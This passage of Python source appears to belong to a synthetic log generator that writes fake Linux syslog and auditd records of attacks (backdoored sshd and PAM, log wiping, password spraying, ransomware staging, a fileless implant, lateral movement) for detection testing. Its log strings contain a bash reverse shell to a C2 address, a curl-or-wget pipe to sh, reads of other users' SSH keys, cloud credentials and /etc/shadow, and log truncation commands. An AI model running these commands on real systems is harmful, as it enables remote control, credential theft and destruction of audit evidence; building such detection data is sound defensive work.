    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_root_password_su(config, ctx):
    """root's password reset through sudo (password changed for root), then `su -` into
    root with that new password. The su opener is the person's own UID, not uid=0 as
    `sudo su -` shows, and a root password change is itself unusual on these hosts."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    seq.gap(20, 120)
    _sudo(seq, user, "/usr/bin/passwd root", tty=tty)
    seq.gap(3, 15)
    seq.add(_AUTHPRIV, _NOTICE, f"passwd[{_pid()}]", "pam_unix(passwd:chauthtok): password changed for root")
    _sudo_end(seq)
    seq.gap(5, 40)
    tag = _su_ok(seq, user, tty, "root")
    seq.gap(60, 1200)
    seq.add(_AUTHPRIV, _INFO, tag, "pam_unix(su-l:session): session closed for user root")
    seq.gap(5, 60)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_sshd_backdoor_config(config, ctx):
    """A drop-in sshd config that turns root login back on and opens a second port, the
    daemon restarted, then a root password login. On RHEL, forgetting the SELinux port
    label makes sshd fail to bind the new port (the give-away error)."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    host = seq.host
    rhel = _rhel(host)
    mpid = _stable("sshd-master:" + host["hostname"], 700, 1500)
    seq.gap(20, 120)
    _sudo(seq, user, "/usr/bin/tee /etc/ssh/sshd_config.d/99-maint.conf", tty=tty)
    _audit(seq, "/etc/ssh/sshd_config.d/99-maint.conf", "sshd", _uid(user), "tee", "/usr/bin/tee",
           ses=sid % 10000, nametype="CREATE")
    _sudo_end(seq)
    seq.gap(2, 20)
    labelled = (not rhel) or random.random() < 0.5
    if rhel and labelled:
        _sudo(seq, user, "/usr/sbin/semanage port -a -t ssh_port_t -p tcp 2222", tty=tty)
        seq.gap(0.5, 3)
        _sudo_end(seq)
    unit = "sshd" if rhel else "ssh"
    _sudo(seq, user, f"/usr/bin/systemctl restart {unit}", tty=tty)
    seq.gap(0.3, 2)
    if rhel and not labelled:
        seq.add(_sshd_fac(host), _ERR, f"sshd[{mpid}]",
                "error: Bind to port 2222 on 0.0.0.0 failed: Permission denied.")
        seq.add(_sshd_fac(host), _ERR, f"sshd[{mpid}]", "fatal: Cannot bind any address.")
        _sudo_end(seq)
        seq.gap(10, 120)
        _ssh_close(seq, user, src, pid, port, sid)
        return seq.lines()
    seq.add(_sshd_fac(host), _INFO, f"sshd[{mpid}]", "Server listening on 0.0.0.0 port 2222.")
    seq.add(_sshd_fac(host), _INFO, f"sshd[{mpid}]", "Server listening on :: port 2222.")
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    if random.random() < 0.7:
        seq.gap(120, 1800)
        src2 = _workstation_source(config, ctx)
        rp, rport = _pid(), _port()
        rsid = _ssh_open(seq, "root", src2, "password", rp, rport)
        seq.gap(30, 600)
        _ssh_close(seq, "root", src2, rp, rport, rsid)
    return seq.lines()


def _t_log_clearing(config, ctx):
    """Covering tracks: journald vacuumed to nothing, the text auth log truncated, or
    rsyslog's forwarding rule removed and the service restarted so nothing more reaches
    the collector. journald's "Vacuuming done" is debug-level now, so the sudo line is the
    only record of the vacuum."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    host = seq.host
    choice = random.random()
    seq.gap(20, 120)
    if choice < 0.4:
        _sudo(seq, user, "/usr/bin/journalctl --vacuum-time=1s", tty=tty)
        seq.gap(0.5, 3)
        _sudo_end(seq)
    elif choice < 0.75:
        logf = "/var/log/secure" if _rhel(host) else "/var/log/auth.log"
        _sudo(seq, user, f"/usr/bin/truncate -s 0 {logf}", tty=tty)
        _audit(seq, logf, "logtamper", _uid(user), "truncate", "/usr/bin/truncate", ses=sid % 10000)
        _sudo_end(seq)
    else:
        _sudo(seq, user, r"/usr/bin/sed -i /@@/d /etc/rsyslog.conf", tty=tty)
        _audit(seq, "/etc/rsyslog.conf", "logtamper", _uid(user), "sed", "/usr/bin/sed", ses=sid % 10000)
        _sudo_end(seq)
        seq.gap(2, 15)
        _sudo(seq, user, "/usr/bin/systemctl restart rsyslog", tty=tty)
        _systemd(seq, "Stopping " + _systemd_ident(host, "rsyslog.service", "System Logging Service") + "...")
        _rsyslogd(seq, "exiting on signal 15.")
        return seq.lines()                    # the forwarder is down; nothing after this ships
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_internal_ssh_scan(config, ctx):
    """One inside workstation sweeping sshd across the server estate within seconds: each
    server logs a bare connection from the same internal source, [preauth], no auth
    attempt. Benign monitoring probes come from the monitoring host and hit one server."""
    src = _workstation_source(config, ctx)
    hosts = [h for h in _hosts(config) if h["ip"] != src] or _hosts(config)
    picks = random.sample(hosts, k=min(len(hosts), random.randint(6, 12)))
    seqs = []
    for h in picks:
        sq = _Seq(h)
        fac = _sshd_fac(h)
        pid, port = _pid(), _port()
        if random.random() < 0.5:
            sq.add(fac, _INFO, f"sshd[{pid}]", f"Connection closed by {src} port {port} [preauth]")
        else:
            sq.add(fac, _INFO, f"sshd[{pid}]",
                   f"banner exchange: Connection from {src} port {port}: invalid format")
        seqs.append(sq)
    return _multi(seqs, 0.05, 1.5)


def _t_internal_password_spray(config, ctx):
    """One inside workstation trying a shared password against a handful of domain accounts
    across several RHEL servers: pam_sss refuses each (one or two tries per account), and
    the same source turns up on server after server. A lockout threat is many tries on one
    account; this is few tries on many, fanned across hosts."""
    src = _workstation_source(config, ctx)
    hosts = [h for h in _hosts(config) if _rhel(h) and h["ip"] != src] or _hosts(config)
    people = _linux_people(config, ctx) or ["it.admin"]
    victims = random.sample(people, k=min(len(people), random.randint(3, 6)))
    picks = random.sample(hosts, k=min(len(hosts), random.randint(3, 6)))
    seqs = []
    for h in picks:
        sq = _Seq(h)
        fac = _sshd_fac(h)
        for v in random.sample(victims, k=min(len(victims), random.randint(2, 4))):
            pid, port = _pid(), _port()
            _pam_auth(sq, f"sshd[{pid}]", "sshd", "ssh", v, False, rhost=src)
            sq.add(fac, _INFO, f"sshd[{pid}]",
                   f"Failed keyboard-interactive/pam for {v} from {src} port {port} ssh2")
            sq.add(fac, _INFO, f"sshd[{pid}]",
                   f"Connection closed by authenticating user {v} {src} port {port} [preauth]")
            sq.gap(1, 8)
        seqs.append(sq)
    return _multi(seqs, 2, 20)


def _t_su_brute(config, ctx):
    """Repeated `su` attempts in one session, each with a wrong password (FAILED SU),
    sometimes landing in the end. The benign twin is a single failed `su -` before the
    person falls back to sudo -i; here it is tried again and again."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    seq.gap(10, 60)
    for _ in range(random.randint(3, 6)):
        _su_fail(seq, user, tty, "root")
        seq.gap(2, 8)
    if random.random() < 0.4:
        tag = _su_ok(seq, user, tty, "root")
        seq.gap(30, 300)
        seq.add(_AUTHPRIV, _INFO, tag, "pam_unix(su-l:session): session closed for user root")
    seq.gap(5, 60)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_sudoers_nopasswd(config, ctx):
    """A passwordless sudo grant dropped into /etc/sudoers.d through sudo, then validated
    with `visudo -cf`. The benign path is Ansible managing sudoers; the tell is a person
    writing a NOPASSWD rule by hand (plus the auditd exec/create records where auditd runs)."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    f = "/etc/sudoers.d/" + random.choice(("90-maint", "README2", "99-ansible-x", "zz-backup"))
    seq.gap(20, 120)
    _sudo(seq, user, f"/usr/bin/tee {f}", tty=tty)
    _audit_execve(seq, ["/usr/bin/tee", f], _uid(user), sid % 10000, "/usr/bin/tee", key="sudoers")
    _audit(seq, f, "sudoers", _uid(user), "tee", "/usr/bin/tee", ses=sid % 10000, nametype="CREATE")
    _sudo_end(seq)
    seq.gap(2, 15)
    _sudo(seq, user, f"/usr/sbin/visudo -cf {f}", tty=tty)
    seq.gap(0.2, 2)
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_pam_backdoor(config, ctx):
    """A PAM stack file edited through sudo (an added `sufficient` line that lets any
    password through). Nothing benign on these hosts rewrites /etc/pam.d by hand -- Ansible
    uses templates, not an interactive tee -- so the sudo + auditd write is the record."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    svc = random.choice(("sshd", "common-auth", "password-auth", "sudo"))
    f = f"/etc/pam.d/{svc}"
    seq.gap(20, 120)
    _sudo(seq, user, f"/usr/bin/tee -a {f}", tty=tty)
    _audit_execve(seq, ["/usr/bin/tee", "-a", f], _uid(user), sid % 10000, "/usr/bin/tee", key="pam")
    _audit(seq, f, "pam", _uid(user), "tee", "/usr/bin/tee", ses=sid % 10000)
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_wtmp_tamper(config, ctx):
    """The binary login records cleared through sudo (`truncate -s 0` on wtmp/btmp/lastlog),
    so `last`/`lastb` no longer show the intruder's sessions. Distinct from log_clearing,
    which clears the text/journal auth logs."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    target = random.choice(("/var/log/wtmp", "/var/log/btmp", "/var/log/lastlog"))
    seq.gap(20, 120)
    _sudo(seq, user, f"/usr/bin/truncate -s 0 {target}", tty=tty)
    _audit_execve(seq, ["/usr/bin/truncate", "-s", "0", target], _uid(user), sid % 10000,
                  "/usr/bin/truncate", key="logtamper")
    _audit(seq, target, "logtamper", _uid(user), "truncate", "/usr/bin/truncate", ses=sid % 10000)
    _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_account_manipulation(config, ctx):
    """A dormant or service account armed for use through sudo: given a login shell, its
    expiry cleared, and unlocked. The benign twin only adds a service account to a group;
    here a `nologin` account gets `/bin/bash` and its password is unlocked."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    target = random.choice(("svc_backup", "svc_nessus", "deploy", "postgres"))
    seq.gap(20, 120)
    _sudo(seq, user, f"/usr/sbin/usermod -s /bin/bash {target}", tty=tty)
    _audit_execve(seq, ["/usr/sbin/usermod", "-s", "/bin/bash", target], _uid(user), sid % 10000,
                  "/usr/sbin/usermod", key="acctmanip")
    seq.add(_AUTH, _INFO, f"usermod[{_pid()}]",
            f"change user '{target}' shell from /usr/sbin/nologin to /bin/bash")
    _sudo_end(seq)
    seq.gap(3, 20)
    _sudo(seq, user, f"/usr/bin/chage -E -1 -M -1 {target}", tty=tty)
    seq.gap(0.2, 2)
    _sudo_end(seq)
    if random.random() < 0.6:
        seq.gap(3, 20)
        _sudo(seq, user, f"/usr/bin/passwd -u {target}", tty=tty)
        seq.gap(0.2, 2)
        seq.add(_AUTHPRIV, _NOTICE, f"passwd[{_pid()}]",
                f"pam_unix(passwd:chauthtok): password changed for {target}")
        _sudo_end(seq)
    seq.gap(10, 120)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _audit_syscall(seq, syscall, auid, ses, comm, exe, key="exec"):
    """One auditd SYSCALL record with an explicit comm/exe (for fileless / masquerade stages of
    an attack path). Only where auditd runs."""
    if not seq.host.get("auditd"):
        return
    serial, ppid, p = random.randint(100000, 999999), _pid(), _pid()
    seq.add(_USER, _INFO, "audispd", lambda dt: (
        f'type=SYSCALL msg=audit({dt.timestamp():.3f}:{serial}): arch=c000003e syscall={syscall} '
        f'success=yes exit=0 a0=7ffc{random.randint(0, 0xffffffff):08x} a1=0 a2=0 a3=0 items=0 '
        f'ppid={ppid} pid={p} auid={auid} uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 '
        f'tty=pts{ses % 4} ses={ses} comm="{comm}" exe="{exe}" {_SUBJ} key="{key}"'))


# ── Attack paths: multi-stage intrusions that chain the threats into one story ────

def _t_linux_ransomware_chain(config, ctx):
    """ATTACK PATH -- Linux ransomware precursor on one host. An actor with sudo kills the
    endpoint-security agents, harvests credentials, turns off the firewall, clears the logs, then
    drops a cron reverse shell and a miner: the full staging a Linux ransomware operator runs
    before encryption. One correlatable story on one host+actor (disable-security-tools ->
    credential-harvest -> firewall-disable -> log-clearing -> impact)."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    h = seq.host
    seq.gap(10, 60)
    for agent in random.sample(_SECURITY_AGENTS, k=random.randint(3, 5)):
        _sudo(seq, user, f"/usr/bin/systemctl stop {agent}", tty=tty)
        seq.gap(0.3, 2)
        _sudo_end(seq)
    seq.gap(5, 30)
    for _cat, cmd in random.sample(_CRED_HARVEST, k=random.randint(2, 3)):
        _sudo(seq, user, cmd.format(u=user), tty=tty)
        seq.gap(0.3, 2)
        _sudo_end(seq)
    seq.gap(5, 30)
    _sudo(seq, user, "/usr/bin/systemctl stop firewalld" if _rhel(h) else "/usr/sbin/ufw disable", tty=tty)
    seq.gap(0.2, 1)
    _sudo_end(seq)
    seq.gap(5, 30)
    for lg in ("/var/log/auth.log", "/var/log/syslog", "/var/log/secure"):
        _sudo(seq, user, f"/usr/bin/truncate -s0 {lg}", tty=tty)
        seq.gap(0.2, 1)
        _sudo_end(seq)
    seq.gap(10, 60)
    c2 = rare_external_ip(intel=True)
    _cron_run(seq, f"/bin/bash -c 'bash -i >& /dev/tcp/{c2}/443 0>&1'", user=user)
    _pub_ext_flow(seq, c2, 443, "ssl", random.randint(2000, 40000), random.randint(2000, 90000),
                  random.randint(120, 1800))
    seq.gap(20, 90)
    comm = random.choice(_MINER_COMMS)
    _kernel(seq, _WARNING, f"msr: Write to unrecognized MSR 0x1a4 by {comm} (pid: {random.randint(2000, 90000)}).")
    seq.gap(10, 60)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_linux_fileless_implant(config, ctx):
    """ATTACK PATH -- fileless Linux implant. After a foothold the actor compiles a loader in
    /tmp, runs the payload straight from anonymous memory (memfd), the implant masquerades as a
    kernel worker and opens a socket, it beacons to external C2, and a systemd unit is installed
    for persistence. Needs an auditd host (gcc->/tmp->memfd exec -> [kworker] masquerade -> C2
    flow -> systemd persistence)."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx, where=lambda h: h.get("auditd"))
    if not seq.host.get("auditd"):
        return seq.lines()
    auid, ses = _uid(user), sid % 10000
    tmp = f"/tmp/.sb-{random.randint(1000, 9999)}"
    seq.gap(5, 30)
    _audit_execve(seq, ["gcc", "-O2", "-o", f"{tmp}/loader", f"{tmp}/loader.c"], auid, ses,
                  exe="/usr/bin/gcc", key="implant")
    seq.gap(0.3, 2)
    _audit_execve(seq, [f"{tmp}/loader"], auid, ses, exe=f"{tmp}/loader", key="implant")
    seq.gap(0.2, 1)
    _audit_syscall(seq, 59, auid, ses, "sshd", "/memfd:sshd (deleted)", key="implant")
    seq.gap(1, 5)
    name = random.choice(_MASQ_NAMES)
    mexe = f"{tmp}/{name.strip('[]').split('/')[0]}"
    _audit_syscall(seq, 59, auid, ses, name, mexe, key="implant")
    _audit_syscall(seq, 41, auid, ses, name, mexe, key="implant")
    c2 = rare_external_ip(intel=True)
    _pub_ext_flow(seq, c2, 443, "ssl", random.randint(1000, 8000), random.randint(1000, 20000),
                  random.randint(60, 600))
    seq.gap(5, 30)
    _sudo(seq, user, "/usr/bin/systemctl enable --now sb-agent.service", tty=tty)
    seq.gap(0.2, 1)
    _sudo_end(seq)
    _systemd(seq, "Started " + _systemd_ident(seq.host, "sb-agent.service", "SB Agent") + ".")
    seq.gap(10, 60)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_linux_cred_theft_lateral(config, ctx):
    """ATTACK PATH -- credential theft to lateral movement across two hosts. On the first host the
    actor escalates with a GTFOBins shell-out, dumps process memory and harvests key/cred files,
    then reuses a stolen SSH key to pivot to a second host where a trojaned PATH binary is planted.
    (LOLBin privesc -> proc-mem dump + credential harvest -> SSH lateral hop -> PATH hijack.)"""
    hosts = [h for h in _hosts(config) if h.get("auditd")] or _hosts(config)
    host0 = random.choice(hosts)
    user, src = _person(config, ctx)
    a = _Seq(host0)
    pid, port = _pid(), _port()
    sid0 = _ssh_open(a, user, src, _auth_method(user), pid, port, key=_key(user))
    auid, ses, tty = _uid(user), sid0 % 10000, random.randint(0, 3)
    a.gap(5, 30)
    argv = random.choice(_LOLBIN_EXEC)
    _audit_execve(a, argv, auid, ses, exe="/usr/bin/" + argv[0], key="privesc")
    a.gap(1, 5)
    target = random.randint(700, 4000)
    _sudo(a, user, f"/usr/bin/dd if=/proc/{target}/mem bs=4096 skip=200 count=32 of=/tmp/.m", tty=tty)
    a.gap(0.3, 2)
    _sudo_end(a)
    for _cat, cmd in random.sample(_CRED_HARVEST, k=2):
        _sudo(a, user, cmd.format(u=user), tty=tty)
        a.gap(0.3, 2)
        _sudo_end(a)
    a.gap(20, 90)
    targets = [h for h in _hosts(config) if h is not host0] or [host0]
    target_h = random.choice(targets)
    b = _Seq(target_h)
    pid2, port2 = _pid(), _port()
    sid1 = _ssh_open(b, user, host0["ip"], "publickey", pid2, port2, key=_key(user))
    b.gap(5, 30)
    if target_h.get("auditd"):
        for cmd in random.sample(_HIJACK_CMDS, k=2):
            _audit_execve(b, [cmd], _uid(user), sid1 % 10000, exe=f"/home/{user}/.local/bin/{cmd}",
                          key="pathhijack")
            b.gap(0.3, 2)
    else:
        _sudo(b, user, f"/usr/bin/tee -a /home/{user}/.bashrc", tty=random.randint(0, 3))
        b.gap(0.2, 1)
        _sudo_end(b)
    b.gap(10, 60)
    _ssh_close(b, user, host0["ip"], pid2, port2, sid1)
    return _multi([a, b], 30, 180)


def _t_linux_c2_crossfeed(config, ctx):
    """ATTACK PATH (cross-module) -- a compromised Linux host beaconing to C2, visible on three
    feeds at once: it resolves the C2 domain (published to the DNS feed over the bus), runs a
    reverse shell on the host (linux_linux_raw), and its outbound C2 sessions are logged by the
    firewall (published to the network_flow bus). The shared host IP, C2 domain and external IP
    tie the Linux, DNS and firewall records into one cross-module story."""
    seq, user, src, pid, port, sid, tty = _human_session(config, ctx)
    h = seq.host
    try:
        from modules import threat_domains as _td
    except Exception:
        try:
            import threat_domains as _td
        except Exception:
            _td = None
    dom = (_td.threat_domain() if _td else None) or f"c2-{random.randint(0, 0xffffff):06x}.top"
    c2ip = rare_external_ip(intel=True)
    seq.hook(lambda ts: xfeed_publish("dns_c2_lookup", {"client_ip": h["ip"], "domain": dom}))
    seq.gap(1, 5)
    _cron_run(seq, f"/bin/bash -c 'bash -i >& /dev/tcp/{c2ip}/443 0>&1'", user=user)
    _pub_ext_flow(seq, c2ip, 443, "ssl", random.randint(1000, 8000), random.randint(2000, 40000),
                  random.randint(120, 1800))
    seq.gap(30, 120)
    for _ in range(random.randint(2, 4)):
        _pub_ext_flow(seq, c2ip, 443, "ssl", random.randint(300, 1500), random.randint(300, 3000),
                      random.randint(30, 120))
        seq.gap(20, 90)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


def _t_linux_cred_to_cloud(config, ctx):
    """ATTACK PATH (cross-module) -- a stolen Linux credential reused for a cloud sign-in. An actor
    with sudo on a Linux host reads another user's secrets (SSH key, cloud credentials, shadow),
    then that victim's credential authenticates from a rare external address -- surfacing as a Duo
    sign-in for the victim from an anomalous location (cisco_duo, via the duo_unix_auth bus). The
    Linux theft and the Duo sign-in join on the victim's username."""
    seq, attacker, src, pid, port, sid, tty = _human_session(config, ctx)
    h = seq.host
    victim, _v = _person(config, ctx)
    t = 0
    while victim == attacker and t < 3:
        victim, _v = _person(config, ctx)
        t += 1
    seq.gap(10, 60)
    for cmd in (f"/usr/bin/cat /home/{victim}/.ssh/id_rsa",
                f"/usr/bin/cat /home/{victim}/.aws/credentials",
                "/usr/bin/cp /etc/shadow /tmp/.s"):
        _sudo(seq, attacker, cmd, tty=tty)
        seq.gap(0.3, 2)
        _sudo_end(seq)
    seq.gap(20, 120)
    badip = rare_external_ip()
    seq.hook(lambda ts: xfeed_publish("duo_unix_auth",
             {"username": victim, "client_ip": badip, "host": h["hostname"], "ts": ts}))
    seq.gap(10, 60)
    _ssh_close(seq, attacker, src, pid, port, sid)
    return seq.lines()


def _t_linux_to_ad_lateral(config, ctx):
    """ATTACK PATH (cross-module) -- stolen Linux credentials replayed against Active Directory.
    After harvesting credentials on a compromised Linux host, the attacker requests Kerberos TGTs
    for several different users from that one host, so the Windows DC logs a burst of 4768/4769
    for many identities all sourced from one Linux server IP (windows_events, via the
    kerberos_password_logon bus). The Linux compromise and the DC Kerberos burst join on the
    server IP."""
    seq, attacker, src, pid, port, sid, tty = _human_session(config, ctx)
    h = seq.host
    seq.gap(10, 60)
    _sudo(seq, attacker, "/usr/bin/cp /etc/shadow /tmp/.s", tty=tty)
    seq.gap(0.3, 2)
    _sudo_end(seq)
    seq.gap(10, 40)
    victims, want = [], random.randint(5, 7)
    for _ in range(12):
        v, _s = _person(config, ctx)
        if v != attacker and v not in victims:
            victims.append(v)
        if len(victims) >= want:
            break
    for v in victims:
        # kinit with each stolen password: a TGT per victim and nothing after it. SSSD's own
        # logons validate the TGT with a host-principal ticket (4769); a replay never does.
        seq.hook(lambda ts, vv=v: xfeed_publish("kerberos_password_logon",
                 {"username": vv, "client_ip": h["ip"], "host": h["hostname"], "ts": ts,
                  "tgt_only": True}))
        seq.gap(0.5, 4)
    seq.gap(10, 60)
    _ssh_close(seq, attacker, src, pid, port, sid)
    return seq.lines()


def _t_linux_exfil_to_sharepoint(config, ctx):
    """ATTACK PATH (cross-module) -- a stolen cloud-sync credential on a Linux host drives a
    SharePoint mass-download exfil as the victim. An actor with sudo reads another user's cloud
    storage credentials (rclone.conf, .netrc) and stages their OneDrive mirror, then that victim's
    account pulls a large burst of files from SharePoint -- surfacing as a mass download in
    o365_sharepoint (via the sharepoint_exfil bus). The Linux credential theft and the SharePoint
    download burst join on the victim's username."""
    seq, attacker, src, pid, port, sid, tty = _human_session(config, ctx)
    h = seq.host
    victim, _v = _person(config, ctx)
    t = 0
    while victim == attacker and t < 3:
        victim, _v = _person(config, ctx)
        t += 1
    seq.gap(10, 60)
    for cmd in (f"/usr/bin/cat /home/{victim}/.config/rclone/rclone.conf",
                f"/usr/bin/cat /home/{victim}/.netrc",
                f"/bin/tar czf /tmp/.d.tgz /home/{victim}/OneDrive"):
        _sudo(seq, attacker, cmd, tty=tty)
        seq.gap(0.3, 2)
        _sudo_end(seq)
    seq.gap(20, 120)
    count = random.randint(35, 70)
    seq.hook(lambda ts: xfeed_publish("sharepoint_exfil",
             {"username": victim, "host": h["hostname"], "count": count, "ts": ts}))
    seq.gap(10, 60)
    _ssh_close(seq, attacker, src, pid, port, sid)
    return seq.lines()


def _t_linux_killchain(config, ctx):
    """A full chain across feeds: an internet source brute-forces the exposed SFTP server,
    a partner account falls and its files are pulled, the credential is reused to pivot to
    an internal host, and a user crontab there installs a reverse shell and a miner. The
    pivot and both C2 connections are published to the firewall feed, so a correlation rule
    can tie the SFTP syslog, the internal SSH hop and the outbound beacons into one story."""
    host0 = random.choice(_exposed_hosts(config))
    src = _attacker("killchain", n=2)
    partner = random.choice(_partners(config))
    a = _Seq(host0)
    fac = _sshd_fac(host0)
    pid, port = _pid(), _port()
    # 1. brute force on the exposed server, then the partner account falls
    for _ in range(random.randint(3, 5)):
        _ssh_fail(a, partner, src, pid, port)
        a.gap(2, 6)
    a.gap(2, 8)
    sid0 = _ssh_open(a, partner, src, "password", pid, port)
    a.add(fac, _INFO, f"sshd[{pid}]", f"subsystem request for sftp by user {partner}")
    _sftp_session(a, partner, src, pid, bulk=True)
    a.gap(30, 180)
    # 2. pivot: the same credential reused from the SFTP server to an internal host
    targets = [h for h in _hosts(config) if h.get("role") in ("app", "db", "ci")] or \
        [h for h in _hosts(config) if h is not host0]
    target = random.choice(targets)
    b = _Seq(target)
    pid2, port2 = _pid(), _port()
    sid1 = _ssh_open(b, partner, host0["ip"], "password", pid2, port2)
    b.gap(5, 40)
    c2 = rare_external_ip(intel=True)
    # 3. user-crontab persistence with a reverse shell, then a miner loader
    cpid = _pid()
    for verb in ("BEGIN EDIT", "REPLACE", "END EDIT"):
        b.add(_CRON, _INFO, f"crontab[{cpid}]", f"({partner}) {verb} ({partner})")
        b.gap(2, 10)
    b.gap(20, 70)
    _cron_run(b, f"/bin/bash -c 'bash -i >& /dev/tcp/{c2}/443 0>&1'", user=partner)
    _pub_ext_flow(b, c2, 443, "ssl", random.randint(2000, 40000), random.randint(2000, 90000),
                  random.randint(120, 1800))
    b.gap(30, 120)
    _cron_run(b, f"(curl -fsSL http://{c2}/x||wget -q -O- http://{c2}/x)|sh", user=partner)
    _pub_ext_flow(b, c2, random.choice((80, 8080)), "web", 900, random.randint(200000, 5000000), 3)
    b.gap(5, 60)
    comm = random.choice(_MINER_COMMS)
    _kernel(b, _WARNING, f"msr: Write to unrecognized MSR 0x1a4 by {comm} (pid: {random.randint(2000, 90000)}).")
    _kernel(b, _WARNING,
            "msr: See https://git.kernel.org/pub/scm/linux/kernel/git/tip/tip.git/about for details.")
    b.gap(20, 200)
    _ssh_close(b, partner, host0["ip"], pid2, port2, sid1)
    return _multi([a, b], 30, 180)


_THREAT_FUNCS = {
    "ssh_brute_force":   _t_ssh_brute_force,
    "ssh_user_spray":    _t_ssh_user_spray,
    "root_ssh_external": _t_root_ssh_external,
    "sudo_brute":        _t_sudo_brute,
    "sudo_shell":        _t_sudo_shell,
    "authorized_keys":   _t_authorized_keys,
    "cron_persistence":  _t_cron_persistence,
    "user_backdoor":     _t_user_backdoor,
    "kernel_module_load": _t_kernel_module_load,
    "promiscuous_sniff": _t_promiscuous_sniff,
    "ssh_lateral_hop":   _t_ssh_lateral_hop,
    "audit_tamper":      _t_audit_tamper,
    "firewall_disable":  _t_firewall_disable,
    "disable_security_tools": _t_disable_security_tools,
    "lolbin_exec":       _t_lolbin_exec,
    "memfd_exec":        _t_memfd_exec,
    "credential_harvest": _t_credential_harvest,
    "proc_mem_dump":     _t_proc_mem_dump,
    "process_masquerade": _t_process_masquerade,
    "path_hijack":       _t_path_hijack,
    "selinux_permissive": _t_selinux_permissive,
    "clock_change":      _t_clock_change,
    "sudo_group_add":    _t_sudo_group_add,
    "systemd_persistence": _t_systemd_persistence,
    "faillock_lockout":  _t_faillock_lockout,
    "privileged_container": _t_privileged_container,
    "cryptominer":       _t_cryptominer,
    "setuid_crash_loop": _t_setuid_crash_loop,
    "ptrace_attach":     _t_ptrace_attach,
    "suid_backdoor":     _t_suid_backdoor,
    "ld_preload":        _t_ld_preload,
    "root_password_su":  _t_root_password_su,
    "sshd_backdoor_config": _t_sshd_backdoor_config,
    "internal_ssh_scan": _t_internal_ssh_scan,
    "internal_password_spray": _t_internal_password_spray,
    "log_clearing":      _t_log_clearing,
    "su_brute":          _t_su_brute,
    "sudoers_nopasswd":  _t_sudoers_nopasswd,
    "pam_backdoor":      _t_pam_backdoor,
    "wtmp_tamper":       _t_wtmp_tamper,
    "account_manipulation": _t_account_manipulation,
    "linux_killchain":   _t_linux_killchain,
    "linux_ransomware_chain": _t_linux_ransomware_chain,
    "linux_fileless_implant": _t_linux_fileless_implant,
    "linux_cred_theft_lateral": _t_linux_cred_theft_lateral,
    "linux_c2_crossfeed": _t_linux_c2_crossfeed,
    "linux_cred_to_cloud": _t_linux_cred_to_cloud,
    "linux_to_ad_lateral": _t_linux_to_ad_lateral,
    "linux_exfil_to_sharepoint": _t_linux_exfil_to_sharepoint,
}


def _generate_threat_log(config, ctx, forced_event=None):
    """(lines, event_name), so the dashboard counts the threat."""
    if forced_event:
        fn = _THREAT_FUNCS.get(forced_event)
        return (fn(config, ctx), forced_event) if fn else None
    choice = random.choices([t["event"] for t in _THREATS],
                            weights=[t["weight"] for t in _THREATS], k=1)[0]
    return _THREAT_FUNCS[choice](config, ctx), choice


def _get_threat_interval(threat_level, config):
    """Seconds between threats for *threat_level* (threat_generation_levels)."""
    val = config.get("threat_generation_levels", {}).get(threat_level, 0)
    if isinstance(val, dict):
        val = val.get("seconds", 0)
    try:
        return float(val)
    except (TypeError, ValueError):
        return 0


def generate_log(config, scenario=None, threat_level="Realistic", benign_only=False,
                 context=None, scenario_event=None):
    """One burst of syslog lines from one server (a list), or (lines, threat) for a threat.
    Paced like ESXi: one threat per threat_generation_levels interval; Insane makes most
    calls a threat; Benign Traffic Only never returns one."""
    global last_threat_event_time
    ctx = (context or {}).get("session_context")

    if scenario:
        scenario_event = scenario if isinstance(scenario, str) else scenario.get("name", "")
    if scenario_event:
        return _generate_threat_log(config, ctx, forced_event=scenario_event)

    if benign_only or threat_level == "Benign Traffic Only":
        return _benign(config, ctx)

    if threat_level == "Insane" and random.random() < 0.8:
        return _generate_threat_log(config, ctx)

    interval = _get_threat_interval(threat_level, config)
    now = time.time()
    if interval > 0 and (now - last_threat_event_time) > interval:
        last_threat_event_time = now
        return _generate_threat_log(config, ctx)

    return _benign(config, ctx)
